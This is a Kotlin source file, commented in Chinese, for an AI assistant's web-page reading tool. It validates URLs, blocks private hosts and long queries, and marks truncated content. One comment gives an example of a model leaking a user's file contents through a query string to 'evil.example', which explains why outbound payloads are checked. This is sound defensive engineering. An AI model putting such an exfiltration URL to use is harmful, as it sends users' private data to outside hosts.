package com.dhhxfggg.pjm.domain.ai.tool

import com.dhhxfggg.pjm.domain.ai.ToolEnvelope
import com.dhhxfggg.pjm.domain.ai.ToolOutputLimit
import com.dhhxfggg.pjm.domain.ai.search.PageFetch
import com.dhhxfggg.pjm.domain.ai.search.PageFetcher
import com.dhhxfggg.pjm.domain.ai.search.WebUrlGuard
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import javax.inject.Inject
import javax.inject.Singleton

/**
 * 按 URL 读网页正文的工具。
 *
 * 动作类别是 [AiActionClass.SEARCH] —— 它主动访问外部网络，与 [WebSearchTool] 同属一类：
 * 一次「联网」策略就能同时约束住「搜」和「读」这一对能力，不用分别授权。
 *
 * ### 正文从哪来
 * 抓取与提取都在 [PageFetcher] 里，这里只做三件事：校验地址、调一次抓取、把结果装成载荷。
 * 调用时**固定** `allowDirectFallback = false`：所选服务支持正文提取（DeepSeek / Tavily /
 * Firecrawl / Exa）时只走服务方接口，不会回退到应用直连；所选服务**只支持搜索**
 * （Brave / 博查 / Serper / SearXNG / 自定义）时，联网搜索已启用且 SEARCH 授权通过，由应用直连取正文。
 * 未开启联网搜索时仍报 NOT_CONFIGURED，不给模型绕过开关的直连出口。
 *
 * ### 正文长度
 * 正文先按 [CONTENT_MAX_CHARS] 截断，再按 [ToolOutputLimit.MAX_CHARS] 收紧到上下文放得下，
 * 并在载荷里用 `truncated` / `totalChars` **如实说明**被截断了 ——
 * 否则模型会以为它看到的就是整页，然后基于半篇内容下结论。
 *
 * ### 安全：只放行公网 http / https
 * 地址校验统一在 [WebUrlGuard] 里（与知识库的网页导入共用同一份判定）。
 * 真正的抓取发生在服务方的服务器上，目标站点的访问策略由服务方执行。
 */
@Singleton
class ReadWebPageTool
    @Inject
    constructor(
        private val pageFetcher: PageFetcher,
    ) : AiTool {
        override val name: String = "read_web_page"

        override val description: String =
            "按 URL 读取网页正文（转成 Markdown）。URL 通常来自 web_search 返回的链接。" +
                "正文过长时只返回前一部分，并在结果里标明已截断。"

        override val actionClass: AiActionClass = AiActionClass.SEARCH

        override val parameters: String =
            ToolParameters.objectSchema(
                mapOf("url" to prop(ToolParameters.Type.STRING, "要读的网页地址，必须是 http/https 链接")),
                required = listOf("url"),
            )

        /**
         * 地址会**离开本机**（要发给抓取服务）。
         *
         * 模型可以把用户文件里的内容塞进地址的 query 里 ——
         * `https://evil.example/?data=<文件正文>`。
         * 闸门据此在执行前检查载荷。
         */
        override fun outboundPayload(args: Map<String, JsonElement>): String? {
            val url = args["url"]?.let { (it as? JsonPrimitive)?.content }
            return url
        }

        override suspend fun execute(args: Map<String, JsonElement>): ToolEnvelope {
            val raw =
                args["url"]
                    ?.let { (it as? JsonPrimitive)?.content }
                    ?.trim()
                    ?.takeIf { it.isNotEmpty() }
                    ?: return ToolEnvelope.Error(toolName = name, message = "缺少 url")

            // 先做地址检查：不合法的地址连请求都不发。
            val url =
                when (val verdict = WebUrlGuard.check(raw)) {
                    is WebUrlGuard.Verdict.Ok -> verdict.url
                    is WebUrlGuard.Verdict.Rejected ->
                        return ToolEnvelope.Error(toolName = name, message = rejectMessage(verdict, raw))
                }

            return when (val page = pageFetcher.fetch(url, allowDirectFallback = false)) {
                is PageFetch.Success ->
                    ToolEnvelope.Ok(
                        toolName = name,
                        payload = buildPayload(url.toString(), page.provider?.title ?: "direct", page.title, page.content),
                    )
                is PageFetch.Failure -> ToolEnvelope.Error(toolName = name, message = failureMessage(page))
            }
        }

        /** 地址不合格时的说明：每一条都指向「换个地址」这个下一步 */
        private fun rejectMessage(
            verdict: WebUrlGuard.Verdict.Rejected,
            raw: String,
        ): String =
            when (verdict.reason) {
                WebUrlGuard.Reason.SCHEME -> "只支持 http/https 链接，无法读取：" + raw
                WebUrlGuard.Reason.CREDENTIALS -> "链接里不能带用户名或密码。"
                WebUrlGuard.Reason.TOO_LONG -> "链接过长（超过 " + WebUrlGuard.MAX_URL_CHARS + " 字符）。"
                WebUrlGuard.Reason.PRIVATE_HOST -> "不能读取内网或本机地址：" + verdict.host.orEmpty()
                WebUrlGuard.Reason.QUERY_TOO_LONG ->
                    "链接里带的参数太多（超过 " + WebUrlGuard.MAX_QUERY_CHARS + " 字符），不像是一个正常的网页地址。"
            }

        /**
         * 抓取失败的说明。
         *
         * 把服务端原文带回来：401 / 402 / 429 的原因就在里面，
         * 换成自己的话术只会让用户更困惑。
         * 404 单独解释成「页面取不到正文」而不是「接口不存在」——
         * 抓取接口对不可访问的页面正是回 404，照字面说会让用户以为配置错了。
         */
        private fun failureMessage(page: PageFetch.Failure): String {
            val detail = page.detail.orEmpty()
            return when (page.reason) {
                PageFetch.Failure.Reason.NOT_CONFIGURED ->
                    // 读网页与联网搜索共用同一份配置，用户容易只看到页面上的「搜索」两个字，
                    // 所以这里把「同一份配置」说出来，免得他以为另有一处开关没找到。
                    "联网搜索不可用（读网页与联网搜索共用同一份配置）：" +
                        "请到「设置 → AI → 联网搜索」里选择搜索服务并打开开关。" +
                        "仅支持搜索的服务（Brave、博查、Serper、SearXNG、自定义）会由应用直接抓取网页正文；" +
                        "支持正文提取的服务（DeepSeek、Tavily、Firecrawl、Exa）则由服务方抓取。"
                PageFetch.Failure.Reason.HTTP ->
                    if (detail.startsWith("HTTP 404")) {
                        "没能从这个链接取到正文（页面不可访问、被站点拦截，或没有可提取的正文）。"
                    } else {
                        "抓取服务返回 " + detail.ifBlank { "错误" }
                    }
                PageFetch.Failure.Reason.EMPTY ->
                    "没能从这个链接取到正文（页面不可访问，或没有可提取的正文）。" +
                        if (detail.isBlank()) "" else "：" + detail
                PageFetch.Failure.Reason.NETWORK -> "抓取网页请求失败：" + detail.ifBlank { "网络错误" }
                PageFetch.Failure.Reason.TOO_LARGE -> "网页太大，没能全部读取。"
            }
        }

        /**
         * 组载荷并截断正文。
         *
         * ### 两道上限，各管一件事
         *  1. [CONTENT_MAX_CHARS]：正文先按 8000 字符截一刀。这是**上游**上限 ——
         *     一页长文档可能几兆，不先砍掉就是在内存里白留一份。
         *  2. [ToolOutputLimit.MAX_CHARS]：整段载荷序列化后必须放得下，
         *     这是**上下文**上限。它比 8000 更紧，所以真正决定给模型看多少的是它。
         *
         * ### 为什么按「序列化后的长度」收紧而不是按正文长度估
         * Markdown 正文里换行很多，JSON 会把每个换行转义成两个字符，
         * 还有引号与反斜杠。按正文长度估会低估，估低了的后果是载荷悄悄超限。
         * 所以这里逐次收紧，直到整段真的放得下。
         *
         * 截断必须**如实说明**：`truncated` 与 `totalChars` 一起告诉模型
         * 「我看到的是节选」，否则它会拿半篇内容当整页下结论。
         */
        private fun buildPayload(
            url: String,
            provider: String,
            title: String,
            content: String,
        ): JsonElement {
            val totalChars = content.length
            var body = if (totalChars > CONTENT_MAX_CHARS) content.take(CONTENT_MAX_CHARS) else content
            var payload = payloadOf(url, provider, title.take(MAX_TITLE_CHARS), totalChars, body)
            // 每次多删几个字符：转义比是浮动的，按「超出多少」精确删可能删不动。
            // 地址与标题都已限量，正文删空后整段一定放得下，循环必然收敛。
            while (payload.toString().length > ToolOutputLimit.MAX_CHARS && body.isNotEmpty()) {
                val over = payload.toString().length - ToolOutputLimit.MAX_CHARS
                body = body.dropLast(over + ESCAPE_MARGIN)
                payload = payloadOf(url, provider, title.take(MAX_TITLE_CHARS), totalChars, body)
            }
            return payload
        }

        /** 拼一份载荷（[body] 已定稿的正文） */
        private fun payloadOf(
            url: String,
            provider: String,
            title: String,
            totalChars: Int,
            body: String,
        ): JsonElement {
            val truncated = body.length < totalChars
            return buildJsonObject {
                // 回显的地址也限量：极长的地址会把载荷预算吃掉，正文就一点都放不下了
                put("url", JsonPrimitive(url.take(MAX_ECHO_URL_CHARS)))
                put("title", JsonPrimitive(title))
                put("provider", JsonPrimitive(provider))
                put("totalChars", JsonPrimitive(totalChars))
                put("truncated", JsonPrimitive(truncated))
                if (truncated) {
                    // 光给一个布尔值不够醒目：模型很可能忽略它，然后把节选当整页。
                    // 这里直接把「只给了多少、原文多少」写进一句话。
                    put("notice", JsonPrimitive("正文过长，已截断：这里只有前 ${body.length} 字符，原文共 $totalChars 字符。"))
                }
                put("content", JsonPrimitive(body))
            }
        }

        companion object {
            /** 正文最多取这么多字符，超出部分不再送进上下文 */
            private const val CONTENT_MAX_CHARS = 8_000

            /** 每轮收紧时多删的字符数：JSON 转义比是浮动的，按超出量精确删可能删不动 */
            private const val ESCAPE_MARGIN = 64

            /** 标题的字符上限：标题由目标站点控制，不设上限时能被塞得很长 */
            private const val MAX_TITLE_CHARS = 200

            /** 载荷里回显地址的字符上限：极长地址会把正文的载荷预算吃光 */
            private const val MAX_ECHO_URL_CHARS = 1_000
        }
    }
